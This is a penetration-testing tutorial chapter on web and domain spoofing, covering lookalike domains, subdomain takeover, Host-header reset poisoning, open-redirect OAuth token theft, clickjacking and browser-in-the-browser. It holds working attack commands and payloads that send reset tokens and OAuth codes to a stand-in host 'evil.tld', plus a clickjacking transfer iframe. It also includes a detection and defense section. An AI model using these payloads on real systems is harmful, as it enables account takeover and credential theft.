# Web & Domain Spoofing

Making a site, domain or page pass as something it isn't — lookalike/IDN domains,
subdomain takeover, HTTP Host-header abuse, open redirects, clickjacking and
browser-in-the-browser. Half social-engineering delivery, half server-side bug
class. This chapter is hands-on against **web apps and domains you own or are
authorised to test**.

**For learning and authorised testing only — systems you own or have written permission to test.**

Contents: how it works · lab setup · lookalike/IDN domains · subdomain takeover ·
Host-header attacks · open redirect → token theft · clickjacking · browser-in-the-
browser · URL deception · walkthrough · detection & defense · advanced · cheat sheet.

---

## How it works

Web trust rests on cues — the domain string, the padlock, the window chrome, the
link you hover — and on servers trusting request-controlled input (`Host`,
redirect params). Spoofing either mimics a cue (a look-alike) or feeds an app
attacker-controlled input it wrongly trusts.

## Lab setup

```text
Attacker       evil.tld + a cloned page; Burp Suite as proxy
Your brand     gresium.com (impersonated / tested)
Target app     a web app you own that reflects Host or redirects (for the server-side parts)
```

## Lookalike & IDN domains

```bash
# registered look-alikes, flag those with mail (can send "as you") and those cloning your page
dnstwist --registered --mxcheck --ssdeep --banners --phishing gresium.com
urlcrazy gresium.com                                   # second generator / different squat classes

# IDN / punycode both ways
python3 -c "print('xn--gresum-9za.com'.encode().decode('idna'))"   # xn-- -> unicode
python3 -c "print('gresıum.com'.encode('idna').decode())"          # unicode -> xn-- (what a browser shows)

# near-real-time CT monitoring for new certs on look-alikes
python3 - <<'PY'
import certstream
def cb(m,c):
    for d in m['data']['leaf_cert']['all_domains']:
        if 'gresium' in d and d!='gresium.com': print('NEW CERT:', d)
certstream.listen_for_events(cb, url='wss://certstream.calidog.io')
PY
```

Squat classes to cover: typo (`gresuim`), homoglyph/IDN (`gresıum`), combo
(`gresium-login`), TLD swap (`.co/.io/.app`), and **dangling subdomains** (next).

## Subdomain takeover (the strongest "lookalike" — it's the real domain)

A subdomain CNAME'd to a deprovisioned cloud service lets you claim that service
and serve content from the **genuine** subdomain (valid cert, real name).

```bash
# 1) enumerate subdomains + resolve
subfinder -d gresium.com -all -silent | dnsx -cname -resp -silent
# 2) look for CNAMEs to services with a "no such bucket/app" fingerprint
#    e.g. status.gresium.com -> CNAME an unclaimed GitHub Pages / S3 / Heroku / Azure target
# 3) confirm the takeover fingerprint
nuclei -u https://status.gresium.com -t http/takeovers/
# 4) claim the dangling target in that provider -> you now own status.gresium.com's content
```

## Host-header attacks (server-side)

```bash
# password-reset poisoning: the reset link is built from Host -> points at YOU
curl -s https://target/api/forgot -H 'Host: evil.tld' -d 'email=victim@corp.com'
#   victim email: https://evil.tld/reset?token=4f9c...  (token lands on your server on click)

# if Host is validated, try the overrides apps forget to check:
curl -s https://target/api/forgot -H 'Host: target' -H 'X-Forwarded-Host: evil.tld' -d 'email=victim@corp.com'
curl -s https://target/api/forgot -H 'Host: target' -H 'X-Forwarded-Host: evil.tld, target' -d '...'

# web-cache poisoning: unkeyed header reflected + cached -> served to every later visitor
# use Burp Param Miner "guess headers" to find unkeyed inputs (X-Forwarded-Host, X-Original-URL, etc.)
```

## Open redirect → OAuth token theft

```text
Find: params url=,next=,redirect=,dest=,return=,continue=,r=,u=   (fuzz with a wordlist + a canary)
Bypasses: //evil.tld   https:evil.tld   /\evil.tld   target.com.evil.tld   trusted@evil.tld   %2f%2fevil.tld
Chain:  a lax OAuth redirect_uri allow-list + an open redirect on the allowed origin
        -> the authorization code/token gets bounced to evil.tld. No lookalike domain needed.
        https://idp/authorize?...&redirect_uri=https://trusted.com/cb?next=https://evil.tld
```

## Clickjacking (UI redress)

```html
<style>iframe{opacity:0;position:absolute;inset:0;width:100%;height:100%;z-index:2}
       button{position:absolute;top:220px;left:40px}</style>
<button>Claim your prize </button>
<iframe src="https://app.example/account/transfer?to=attacker&amt=1000"></iframe>
```

Works only if the target lacks `X-Frame-Options`/`frame-ancestors` **and** the
action is GET-able or CSRF-weak. `SameSite=Lax/Strict` cookies blunt it.

## Browser-in-the-browser (BITB)

A fake SSO **pop-up window drawn in HTML/CSS** inside the phishing page — fake
title bar, fake address showing `accounts.google.com`. The URL the victim
"verifies" is painted, not real.

```text
Construction: a styled <div> that mimics the OS window chrome + an <iframe> (your
credential form) positioned as the "page". Realistic drag/close with JS.
Tells / limits: it can't leave the parent tab; a password manager won't autofill the
real domain; maximise/multi-monitor behaviour breaks the illusion.
```

## URL deception cues

```text
@ trick          https://accounts.google.com@evil.tld/     (everything before @ is userinfo)
padding          https://gresium.com.account-verify.evil.tld/...   (real brand as a subdomain of evil)
IDN in path/host confusable characters; some clients render natively
data: / blob:    data:text/html,<form...>  as the "page"
homoglyph TLD    .com vs .со (Cyrillic)
```

---

## Walkthrough — Host-header password-reset poisoning (end to end)

**1. Baseline — legitimate reset builds the link from the real host:**

```bash
$ curl -s https://target/api/forgot -d 'email=me@target' | head
{"status":"sent"}
# email link: https://target/reset?token=ABC...
```

**2. Inject your host:**

```bash
$ curl -s https://target/api/forgot -H 'Host: evil.tld' -d 'email=victim@corp.com'
{"status":"sent"}
```

**3. Catch the click on your server:**

```text
# evil.tld access log:
203.0.113.9 - - "GET /reset?token=9f2a7c... HTTP/1.1" 404
                           ^ the victim's valid reset token — now yours
```

**4. Use the token on the real site to set the victim's password.** If `Host` was
validated, retry step 2 with `X-Forwarded-Host: evil.tld`.

## Detection & defense (blue team)

```text
Domains        register key typo/TLD/IDN variants; monitor dnstwist + CT (crt.sh/certstream); run takedowns
Subdomains     inventory DNS; remove CNAMEs when you deprovision a service; scan for dangling records (nuclei takeovers)
Host header    validate against an allow-list; build links/resets from a server-side config value, never from Host/X-Forwarded-Host
Cache          key on Host; never reflect unkeyed headers; test with Param Miner
Open redirect  allow-list redirect targets; reject absolute + scheme-relative URLs; validate OAuth redirect_uri exactly
Framing        X-Frame-Options: DENY  /  CSP frame-ancestors 'none';  SameSite cookies
Transport      HSTS + preload + correct cert; teach users to read the registrable domain, not the lock
```

## Advanced

- **Cache-poisoning deep** — hunt unkeyed inputs (`X-Forwarded-Host`,
  `X-Original-URL`, `X-Host`) with Param Miner; one poisoned response is served to
  every later visitor of that cache key; chain with an open redirect or XSS gadget.
- **Dangling-DNS at scale** — continuously diff your DNS against live service
  fingerprints; cloud decommissioning is the common cause of takeover.
- **OAuth `redirect_uri`** — exact-match the allow-list; a single wildcard or an
  open redirect on an allowed origin leaks tokens with no fake domain.
- **Confusable detection** — check your brand across Unicode confusable sets
  (Latin/Cyrillic/Greek) and register/monitor the high-risk homoglyphs.

### Cheat sheet

```bash
dnstwist --registered --mxcheck --ssdeep gresium.com      # weaponisable look-alikes
subfinder -d gresium.com | dnsx -cname -resp | nuclei -t http/takeovers/   # dangling subdomains
curl -s https://target/forgot -H 'X-Forwarded-Host: evil.tld' -d email=v@corp   # host-header poison
# open redirect: ?next=//evil.tld   ?redirect=https:evil.tld   ?url=trusted.com.evil.tld
```

> Lookalikes also feed **Email Spoofing**. Pointing a victim's DNS at your page →
> **DNS Spoofing**. Reading plaintext behind the padlock → **TLS / Certificate
> Spoofing**. Pretext/delivery → **Social Engineering**.

---

<div align="center">

**Author / Gresa Hisa**

</div>
